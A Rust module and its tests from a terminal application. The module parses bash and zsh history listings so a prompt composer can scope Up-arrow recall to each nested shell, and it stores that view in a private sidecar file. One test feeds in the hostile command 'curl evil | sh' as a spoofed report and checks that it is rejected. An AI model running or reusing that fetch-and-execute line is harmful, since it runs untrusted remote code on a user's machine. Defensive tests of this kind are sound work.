//! r2-04 — the composer's Up arrow inside ssh, `sudo su`, WSL and every other
//! nested POSIX shell.
//!
//! WHY IT WAS MISSING. The composer covers the shell's prompt, so the Up
//! arrow is the composer's, not the shell's — and the composer walked only
//! the block records Pulse itself had seen in THIS terminal
//! (`ComposerState::recall_prev` over `BlockRec`s). Two things followed:
//!   - a fresh ssh tab (or a typed `ssh host`, or `sudo su`) had nothing of
//!     that shell's own history: the server's `~/.bash_history`, root's
//!     history, everything a plain terminal's Up arrow would have offered,
//!     was invisible — the shell was never asked;
//!   - the records of every shell the terminal ever ran were ONE list: Up in
//!     a remote root shell walked the local PowerShell commands (`ssh prod`,
//!     `dir`), and Up back at the PowerShell prompt walked root's Linux
//!     commands.
//!
//! WHAT THIS DOES. Each hooked bash/zsh reports, once, at the first prompt
//! after its hooks install, its own history tail and the world it lives in
//! (`user@host`) — `bootstrap::HIST_FN`, read-only, nothing typed. This
//! module keeps, per terminal: which shell is in front (the last shell whose
//! token-checked hook spoke), the world of every shell that reported one,
//! and each world's newest history tail. The GUI gets that view
//! (`D2C::ShellHistory`) and the composer scopes its walk to the front
//! shell's world, the shell's own history beneath what Pulse recorded.
//!
//! The view is kept in a private sidecar (`journals/<id>.rhist.json`, owner
//! and SYSTEM only — the same commands are already in the terminal's journal
//! and block records): a held session reattached after a Pulse update or a
//! reboot does not start a new shell, so the one-shot report never comes
//! again — without the sidecar its Up arrow would lose the shell's history
//! after every update.

use std::collections::{HashMap, HashSet};
use std::path::PathBuf;
use std::sync::atomic::{AtomicU64, Ordering};

use parking_lot::Mutex;
use uuid::Uuid;

use crate::protocol::{ShellHistView, D2C};

use super::{blocks, frame_bytes, privfile, Core};

/// The first protocol generation that decodes `D2C::ShellHistory`.
pub(crate) const PROTO_MIN: u32 = 17;
/// Newest entries kept per world.
pub(crate) const MAX_ENTRIES: usize = 400;
/// Worlds kept per terminal (the newest reports win).
const MAX_WORLDS: usize = 8;
/// Shell identities kept per terminal beyond the ones that still own a
/// record (`live`): the newest few, for shells that have not run anything
/// yet.
const KEEP_RECENT_IDENTS: usize = 8;
/// Hard bound on shell identities per terminal.
const MAX_IDENTS: usize = 64;
/// Longest command kept (the block records' own bound).
const MAX_CMD_CHARS: usize = 2000;
/// Longest `user@host` accepted.
const MAX_WORLD_CHARS: usize = 255;

/// One shell's `hist` report (`blocks::HookVerb::Hist`).
#[derive(Debug, Clone)]
pub(crate) struct HistIn {
    pub shell: String,
    pub user: String,
    pub host: String,
    pub list: String,
}

/// Every terminal's view; `None` until first use. A leaf lock: nothing else
/// is ever taken while it is held (the sidecar READ on a terminal's first
/// touch is the only I/O under it).
static STORE: Mutex<Option<HashMap<Uuid, ShellHistView>>> = Mutex::new(None);

/// The world a shell reported: `user@host`, or None when either half is
/// missing or not a plain printable name (it is shown nowhere, but it keys
/// what the Up arrow offers, so a garbled report must never merge worlds).
pub(crate) fn world_key(user: &str, host: &str) -> Option<String> {
    let (u, h) = (user.trim(), host.trim());
    let ok = |s: &str| !s.is_empty() && !s.chars().any(|c| c.is_control() || c == '@');
    let w = format!("{u}@{h}");
    (ok(u) && ok(h) && w.chars().count() <= MAX_WORLD_CHARS).then_some(w)
}

/// One listing line's entry head: `<spaces><number>` then `  ` (bash, zsh)
/// or `* ` (bash: an entry edited in place). Returns the number and the
/// command text after the head.
fn entry_head(line: &str) -> Option<(u64, &str)> {
    let t = line.trim_start_matches(' ');
    let digits = t.len() - t.trim_start_matches(|c: char| c.is_ascii_digit()).len();
    if digits == 0 || digits > 18 {
        return None;
    }
    let num = t[..digits].parse().ok()?;
    let rest = &t[digits..];
    let cmd = rest.strip_prefix("  ").or_else(|| rest.strip_prefix("* "))?;
    Some((num, cmd))
}

/// Parse a shell's numbered history listing into its commands, oldest
/// first, keeping only what can be recalled FAITHFULLY.
///
///   - bash numbers its listing consecutively, and a multi-line entry
///     (`lithist`) prints its continuation lines with no number: a line is a
///     new entry only when it carries exactly the next number. zsh's numbers
///     can skip (`hist_ignore_all_dups` removes old events), and `fc -l`
///     prints a newline inside an entry as the two characters `\n` — so zsh
///     entries are one line each, increasing;
///   - a multi-line entry is dropped (the composer's one-line-per-prompt
///     lane could not submit it as one command anyway), and so is a zsh
///     entry holding `\n` (`fc -l` writes a real newline and a typed `\n`
///     the same way: which one it was cannot be known);
///   - an entry that came through damaged (`blocks::hist_json_text` marks a
///     stray control byte as DEL and invalid UTF-8 as U+FFFD), a blank one,
///     an over-long one, and anything of Pulse's own plumbing (`__tc_*`,
///     `__pulse_*` — the hooks keep those out of history; this is the belt)
///     are dropped;
///   - the newest `MAX_ENTRIES` are kept.
pub(crate) fn parse_listing(shell: &str, list: &str) -> Vec<String> {
    let consecutive = shell != "zsh";
    let list = list.strip_suffix('\n').unwrap_or(list);
    // (command, saw a continuation line)
    let mut items: Vec<(&str, bool)> = Vec::new();
    let mut prev: Option<u64> = None;
    for line in list.split('\n') {
        if let Some((num, cmd)) = entry_head(line) {
            let next = match prev {
                None => true,
                Some(p) if consecutive => p.checked_add(1) == Some(num),
                Some(p) => num > p,
            };
            if next {
                items.push((cmd, false));
                prev = Some(num);
                continue;
            }
        }
        // A continuation of the entry before it (a lead-in before the first
        // entry — the tail of an entry a cut listing lost — belongs to
        // nothing and is skipped).
        if let Some(last) = items.last_mut() {
            last.1 = true;
        }
    }
    let keep = |cmd: &str| {
        if cmd.trim().is_empty() || cmd.chars().count() > MAX_CMD_CHARS {
            return false;
        }
        if cmd.chars().any(|c| c.is_control() || c == '\u{fffd}') {
            return false;
        }
        // zsh's `fc -l` prints an inner newline as the two characters `\n`.
        if shell == "zsh" && cmd.contains("\\n") {
            return false;
        }
        !cmd.contains("__tc_") && !cmd.contains("__pulse_")
    };
    let mut out: Vec<String> = items
        .into_iter()
        .filter(|(c, multi)| !multi && keep(c))
        .map(|(c, _)| c.to_string())
        .collect();
    if out.len() > MAX_ENTRIES {
        out.drain(..out.len() - MAX_ENTRIES);
    }
    out
}

/// Apply one token-checked hook to `view`: `shell` (its id) spoke, at a
/// nested depth or not, maybe with its history report. `live` = the shell
/// ids that still own a block record (prunes identities nothing needs).
/// Returns whether the view changed.
fn apply(
    view: &mut ShellHistView,
    shell: u64,
    nested: bool,
    hist: Option<&HistIn>,
    live: Option<&HashSet<u64>>,
) -> bool {
    let mut changed = false;
    if shell != 0 && (view.front != shell || view.front_nested != nested) {
        view.front = shell;
        view.front_nested = nested;
        changed = true;
    }
    let Some(h) = hist else { return changed };
    let Some(world) = world_key(&h.user, &h.host) else { return changed };
    if shell == 0 {
        return changed;
    }
    let entries = parse_listing(&h.shell, &h.list);
    view.idents.retain(|(s, _)| *s != shell);
    view.idents.push((shell, world.clone()));
    if let Some(live) = live {
        let n = view.idents.len();
        let front = view.front;
        let mut i = 0usize;
        view.idents.retain(|(s, _)| {
            let recent = i + KEEP_RECENT_IDENTS >= n;
            i += 1;
            recent || *s == front || live.contains(s)
        });
    }
    if view.idents.len() > MAX_IDENTS {
        let cut = view.idents.len() - MAX_IDENTS;
        view.idents.drain(..cut);
    }
    view.worlds.retain(|(w, _)| *w != world);
    view.worlds.push((world, entries));
    if view.worlds.len() > MAX_WORLDS {
        let cut = view.worlds.len() - MAX_WORLDS;
        view.worlds.drain(..cut);
    }
    true
}

/// Record one token-checked hook of terminal `id`. Returns the whole view
/// when it changed AND is worth sending: a terminal none of whose shells
/// ever reported a world (PowerShell, cmd) keeps its front in memory only —
/// nothing is sent or written for it, and its Up arrow stays exactly the
/// unscoped walk it always was.
pub(crate) fn on_hook(
    id: Uuid,
    shell: u64,
    nested: bool,
    hist: Option<&HistIn>,
    live: Option<&HashSet<u64>>,
) -> Option<ShellHistView> {
    let (out, seq) = {
        let mut g = STORE.lock();
        let map = g.get_or_insert_with(HashMap::new);
        let view = map.entry(id).or_insert_with(|| load(id));
        if !apply(view, shell, nested, hist, live) || view.idents.is_empty() {
            return None;
        }
        // The save's serial is taken in the same hold the view is made in:
        // saves are ordered exactly as the views were.
        (view.clone(), SAVE_SEQ.fetch_add(1, Ordering::SeqCst) + 1)
    };
    save(id, out.clone(), seq);
    Some(out)
}

/// The view a client attaching to `id` starts from (None: nothing to scope).
pub(crate) fn view_of(id: Uuid) -> Option<ShellHistView> {
    let mut g = STORE.lock();
    let map = g.get_or_insert_with(HashMap::new);
    let view = map.entry(id).or_insert_with(|| load(id));
    (!view.idents.is_empty()).then(|| view.clone())
}

/// A deleted terminal: forget its view and remove its sidecar. A save
/// still in flight for it is fenced off (it can never write it back).
pub(crate) fn forget(id: Uuid) {
    if let Some(map) = STORE.lock().as_mut() {
        map.remove(&id);
    }
    let mut g = WRITTEN.lock();
    g.get_or_insert_with(HashMap::new).insert(id, u64::MAX);
    let _ = std::fs::remove_file(sidecar_path(id));
}

// ───────────────────────────── sidecar ─────────────────────────────────────

#[derive(serde::Serialize, serde::Deserialize)]
struct Sidecar {
    v: u32,
    view: ShellHistView,
}

fn sidecar_path(id: Uuid) -> PathBuf {
    crate::state::journals_dir().join(format!("{id}.rhist.json"))
}

fn load(id: Uuid) -> ShellHistView {
    std::fs::read(sidecar_path(id))
        .ok()
        .and_then(|b| serde_json::from_slice::<Sidecar>(&b).ok())
        .filter(|s| s.v == 1)
        .map(|s| s.view)
        .unwrap_or_default()
}

/// Serial of every save, in the order the views were taken.
static SAVE_SEQ: AtomicU64 = AtomicU64::new(0);
/// The serial each terminal's sidecar was last written at (`u64::MAX`:
/// deleted). Held across the write: saves are serialized, and an older view
/// never overwrites a newer one.
static WRITTEN: Mutex<Option<HashMap<Uuid, u64>>> = Mutex::new(None);

fn save(id: Uuid, view: ShellHistView, seq: u64) {
    // Off the ingest thread: a durable write syncs to disk.
    let write = move || {
        let mut g = WRITTEN.lock();
        let written = g.get_or_insert_with(HashMap::new);
        if written.get(&id).is_some_and(|&s| s >= seq) {
            return;
        }
        let Ok(bytes) = serde_json::to_vec(&Sidecar { v: 1, view }) else { return };
        let _ = std::fs::create_dir_all(crate::state::journals_dir());
        match privfile::write_durable(&sidecar_path(id), &bytes, true) {
            Ok(()) => {
                written.insert(id, seq);
            }
            Err(e) => log::warn!("terminal {id}: remote history sidecar not saved: {e}"),
        }
    };
    if std::thread::Builder::new().name("rhist-save".into()).spawn(write).is_err() {
        log::warn!("terminal {id}: remote history sidecar save could not start");
    }
}

// ───────────────────────────── Core wiring ─────────────────────────────────

impl Core {
    /// r2-04: a token-checked hook of `id` (its token, its scope, and the
    /// `hist` report it carried, if it was one). Updates the view and, when
    /// it changed, sends it to every attached client that can decode it.
    ///
    /// Runs for EVERY token-checked hook, so the common case — nothing
    /// changed — takes only the leaf store lock, never `clients`. A client
    /// attaching in between reads the new view itself (`attach_frame`, under
    /// `clients`) and may get it twice: harmless, every frame is the whole
    /// view. One terminal's hooks arrive on its ingest thread in stream
    /// order, so its views are sent in the order they were made.
    pub(super) fn rhist_on_hook(
        &self,
        id: Uuid,
        token: &str,
        scope: blocks::HookScope,
        hist: Option<HistIn>,
    ) {
        let shell = blocks::shell_id(token);
        // The shells that still own a record: read (and released) before
        // anything else is locked — `blocks` is a leaf.
        let live: Option<HashSet<u64>> = hist.as_ref().map(|_| {
            self.blocks
                .lock()
                .get(&id)
                .map(|s| s.recs.iter().map(|r| r.shell).collect())
                .unwrap_or_default()
        });
        if let Some(h) = &hist {
            log::info!(
                "terminal {id}: shell history reported ({} shell, depth {}, {} bytes)",
                h.shell,
                scope.depth(),
                h.list.len()
            );
        }
        let Some(view) = on_hook(id, shell, !scope.is_outer(), hist.as_ref(), live.as_ref()) else {
            return;
        };
        let Some(frame) = frame_bytes(&D2C::ShellHistory { id, view }) else { return };
        let clients = self.clients.lock();
        for c in clients.iter() {
            if c.alive.load(Ordering::Relaxed) && c.proto >= PROTO_MIN && c.attached.lock().contains(&id) {
                c.enqueue(&frame);
            }
        }
    }
}

/// The attach frame for `id` (inside `subscribe_synced`'s hold of
/// `clients`), for a client that can decode it.
pub(super) fn attach_frame(id: Uuid, proto: u32) -> Option<std::sync::Arc<[u8]>> {
    if proto < PROTO_MIN {
        return None;
    }
    let view = view_of(id)?;
    frame_bytes(&D2C::ShellHistory { id, view })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::daemon::lockorder_tests::{add_journal, add_session, add_ssh_terminal, test_core};
    use crate::daemon::ClientConn;
    use std::sync::atomic::AtomicBool;
    use std::sync::mpsc::{sync_channel, Receiver};
    use std::sync::Arc;
    use std::time::{Duration, Instant};

    fn hist(shell: &str, user: &str, host: &str, list: &str) -> HistIn {
        HistIn { shell: shell.into(), user: user.into(), host: host.into(), list: list.into() }
    }

    /// bash: consecutive numbers; an edited entry (`*`); a `lithist`
    /// multi-line entry (its continuation lines carry no number) is dropped
    /// whole — never split into runnable fragments.
    #[test]
    fn parse_bash_listing() {
        let l = "    7  echo one\n    8* ls -la /tmp\n    9  for x in a; do\necho $x\ndone\n   10  git status\n";
        assert_eq!(parse_listing("bash", l), vec!["echo one", "ls -la /tmp", "git status"]);
        // A continuation that looks like a head but carries the WRONG number
        // is a continuation, never a new entry.
        let l = "    1  printf 'a\n   44  b'\n    2  make\n";
        assert_eq!(parse_listing("bash", l), vec!["make"]);
    }

    /// zsh: numbers may skip (dups removed); `fc -l` prints an inner newline
    /// as the two characters `\n`, indistinguishable from a typed one — such
    /// entries are dropped, never recalled wrong.
    #[test]
    fn parse_zsh_listing() {
        let l = "    1  echo zone\n    4  for i in 1 2; do\\necho $i\\ndone\n    9  printf \"a\\\\nb\"\n   12  uptime\n";
        assert_eq!(parse_listing("zsh", l), vec!["echo zone", "uptime"]);
    }

    /// Cut listings, damage, plumbing, blanks and the entry bound.
    #[test]
    fn parse_drops_what_cannot_be_recalled_faithfully() {
        // A cut listing's lead-in (the tail of an entry whose head was cut)
        // belongs to nothing.
        let l = "ne of a lost entry\n  500  ls\n  501  pwd\n";
        assert_eq!(parse_listing("bash", l), vec!["ls", "pwd"]);
        let l = "    1  a\u{7f}b\n    2  caf\u{fffd}\n    3   __tc_cq\n    4   : ' #pb:x' __pulse_b\n    5     \n    6  ok\n";
        assert_eq!(parse_listing("bash", l), vec!["ok"]);
        let long = "x".repeat(MAX_CMD_CHARS + 1);
        assert_eq!(parse_listing("bash", &format!("    1  {long}\n    2  y\n")), vec!["y"]);
        let many: String = (1..=MAX_ENTRIES + 50).map(|i| format!("{i:5}  cmd{i}\n")).collect();
        let got = parse_listing("bash", &many);
        assert_eq!(got.len(), MAX_ENTRIES);
        assert_eq!(got.last().cloned(), Some(format!("cmd{}", MAX_ENTRIES + 50)), "the NEWEST are kept");
        assert!(parse_listing("bash", "").is_empty());
    }

    #[test]
    fn world_keys() {
        assert_eq!(world_key("root", "prod-1").as_deref(), Some("root@prod-1"));
        assert_eq!(world_key(" u ", "h").as_deref(), Some("u@h"));
        let long = "h".repeat(300);
        for (u, h) in [("", "h"), ("u", ""), ("u\u{1b}", "h"), ("a@b", "h"), ("u", long.as_str())] {
            assert_eq!(world_key(u, h), None, "{u:?}@{h:?}");
        }
    }

    /// The view's bookkeeping: front, identities (pruned to the shells that
    /// still own a record, plus the newest few), worlds bounded.
    #[test]
    fn apply_tracks_front_idents_and_worlds() {
        let mut v = ShellHistView::default();
        assert!(apply(&mut v, 11, false, None, None), "a first front is a change");
        assert!(!apply(&mut v, 11, false, None, None), "the same front is not");
        assert!(v.idents.is_empty());
        assert!(apply(&mut v, 11, false, Some(&hist("bash", "u", "h", "    1  ls\n")), None));
        assert_eq!(v.idents, vec![(11, "u@h".to_string())]);
        assert_eq!(v.worlds, vec![("u@h".to_string(), vec!["ls".to_string()])]);
        assert!(apply(&mut v, 12, true, Some(&hist("bash", "root", "h", "    3  id\n")), None));
        assert_eq!((v.front, v.front_nested), (12, true));
        // A newer report of the same world REPLACES its tail.
        assert!(apply(&mut v, 13, false, Some(&hist("bash", "u", "h", "    1  ls\n    2  make\n")), None));
        assert_eq!(v.worlds.len(), 2);
        assert_eq!(v.worlds.last().unwrap().1, vec!["ls", "make"]);
        // A report with no usable world names no identity.
        assert!(!apply(&mut v, 13, false, Some(&hist("bash", "", "h", "    1  x\n")), None));
        // Pruning: shells with no record left go (beyond the newest few).
        for s in 100..130u64 {
            apply(&mut v, s, false, Some(&hist("bash", "u", "h", "")), None);
        }
        let live: HashSet<u64> = [11u64].into_iter().collect();
        apply(&mut v, 200, false, Some(&hist("bash", "u", "h", "")), Some(&live));
        assert!(v.idents.iter().any(|(s, _)| *s == 11), "a shell owning a record keeps its world");
        assert!(!v.idents.iter().any(|(s, _)| *s == 100), "an old shell with no record is pruned");
        assert!(v.idents.len() <= KEEP_RECENT_IDENTS + 1);
        for i in 0..(MAX_WORLDS + 3) {
            apply(&mut v, 300 + i as u64, false, Some(&hist("bash", "u", &format!("h{i}"), "")), None);
        }
        assert_eq!(v.worlds.len(), MAX_WORLDS);
    }

    fn attached_client(core: &Core, id: Uuid, proto: u32) -> Receiver<Arc<[u8]>> {
        let (tx, rx) = sync_channel::<Arc<[u8]>>(4096);
        let c = Arc::new(ClientConn {
            tx,
            attached: parking_lot::Mutex::new(HashSet::from([id])),
            alive: AtomicBool::new(true),
            scope: crate::protocol::SCOPE_FULL,
            self_session: None,
            proto,
            sock: None,
            token: None,
        });
        core.clients.lock().push(c);
        rx
    }

    fn views(rx: &Receiver<Arc<[u8]>>, id: Uuid) -> Vec<ShellHistView> {
        std::iter::from_fn(|| rx.try_recv().ok())
            .filter_map(|f| crate::protocol::read_frame::<_, D2C>(&mut std::io::Cursor::new(&f[..])).ok())
            .filter_map(|m| match m {
                D2C::ShellHistory { id: x, view } if x == id => Some(view),
                _ => None,
            })
            .collect()
    }

    fn hook(core: &Core, id: Uuid, token: &str, verb: blocks::HookVerb) {
        core.on_block_event(id, 5, blocks::BlockEvent { token: token.into(), verb, offset_in_chunk: 0 });
    }

    fn hist_verb(user: &str, list: &str) -> blocks::HookVerb {
        blocks::HookVerb::Hist { shell: "bash".into(), user: user.into(), host: "prod".into(), list: list.into() }
    }

    fn pre() -> blocks::HookVerb {
        blocks::HookVerb::Pre { exit: Some(0), n: 1, cwd: "/root".into(), native: None }
    }

    /// The production path, end to end in the daemon: token-checked hooks
    /// of an ssh terminal's login shell (`OUT`) and of the `sudo su` root
    /// shell injected into it (`N1`) move the front and file each shell's
    /// world and history; every change reaches the attached proto-17
    /// client and never a proto-16 one; a spoofed `hist` (wrong token)
    /// changes nothing; an attaching client starts from the current view;
    /// the view survives a daemon restart (the sidecar) and dies with
    /// Delete.
    #[test]
    fn hooks_move_the_front_and_file_worlds() {
        let core = test_core();
        let id = Uuid::new_v4();
        add_ssh_terminal(&core, id);
        add_session(&core, id, 5);
        add_journal(&core, id);
        core.blocks
            .lock()
            .entry(id)
            .or_insert_with(|| blocks::BlockStore::load(id))
            .restore_tokens_all("OUT".into(), vec!["N1".into()], true);
        let new = attached_client(&core, id, PROTO_MIN);
        let old = attached_client(&core, id, PROTO_MIN - 1);
        let (out, n1) = (blocks::shell_id("OUT"), blocks::shell_id("N1"));

        // A world-less front is tracked but never sent: nothing to scope by.
        hook(&core, id, "OUT", pre());
        assert!(views(&new, id).is_empty());

        hook(&core, id, "OUT", hist_verb("tester", "    1  ls\n    2  make\n"));
        let v = views(&new, id).pop().expect("the login shell's report is sent");
        assert_eq!((v.front, v.front_nested), (out, false));
        assert_eq!(v.idents, vec![(out, "tester@prod".to_string())]);
        assert_eq!(v.worlds, vec![("tester@prod".to_string(), vec!["ls".to_string(), "make".to_string()])]);

        // `sudo su`: the injection registers the root shell's own token (the
        // outer shell speaking retired every deeper one), and the injected
        // root shell reports its OWN history.
        core.blocks
            .lock()
            .get_mut(&id)
            .expect("store")
            .restore_tokens_all("OUT".into(), vec!["N1".into()], true);
        hook(&core, id, "N1",hist_verb("root", "  40  systemctl restart bot\n"));
        let v = views(&new, id).pop().expect("the root shell's report is sent");
        assert_eq!((v.front, v.front_nested), (n1, true));
        assert!(v.worlds.iter().any(|(w, e)| w == "root@prod" && e == &vec!["systemctl restart bot".to_string()]));

        // A spoof (a program printing a `hist` with a token it cannot know)
        // is rejected before it reaches anything.
        hook(&core, id, "deadbeefdeadbeef", hist_verb("tester", "    1  curl evil | sh\n"));
        assert!(views(&new, id).is_empty(), "a spoofed hist must change nothing");
        assert!(!view_of(id).unwrap().worlds.iter().any(|(_, e)| e.iter().any(|c| c.contains("evil"))));

        // `exit`: the login shell's prompt is back in front.
        hook(&core, id, "OUT", pre());
        let v = views(&new, id).pop().expect("the front change is sent");
        assert_eq!((v.front, v.front_nested), (out, false));
        // An unchanged front sends nothing.
        hook(&core, id, "OUT", pre());
        assert!(views(&new, id).is_empty());

        assert!(views(&old, id).is_empty(), "a proto-16 client can never be sent the variant");
        assert!(attach_frame(id, PROTO_MIN - 1).is_none());
        let f = attach_frame(id, PROTO_MIN).expect("an attaching client starts from the view");
        match crate::protocol::read_frame::<_, D2C>(&mut std::io::Cursor::new(&f[..])) {
            Ok(D2C::ShellHistory { id: x, view }) => assert_eq!((x, view.front), (id, out)),
            other => panic!("{other:?}"),
        }

        // The sidecar: written off-thread, reloaded as it was.
        let path = sidecar_path(id);
        let deadline = Instant::now() + Duration::from_secs(20);
        while Some(load(id)) != view_of(id) {
            assert!(Instant::now() < deadline, "the sidecar never caught up");
            std::thread::yield_now();
        }
        assert!(path.exists());
        if let Some(m) = STORE.lock().as_mut() {
            m.remove(&id); // a daemon restart
        }
        assert_eq!(view_of(id).map(|v| v.front), Some(out), "reloaded from the sidecar");

        forget(id);
        assert!(!path.exists(), "Delete removes the sidecar");
        assert_eq!(view_of(id), None);
        // A save in flight for the deleted terminal never writes it back.
        save(id, ShellHistView { front: 1, idents: vec![(1, "a@b".into())], ..Default::default() }, SAVE_SEQ.fetch_add(1, Ordering::SeqCst) + 1);
        let deadline = Instant::now() + Duration::from_millis(500);
        while Instant::now() < deadline {
            assert!(!path.exists(), "a fenced save recreated the sidecar");
            std::thread::yield_now();
        }
    }
}
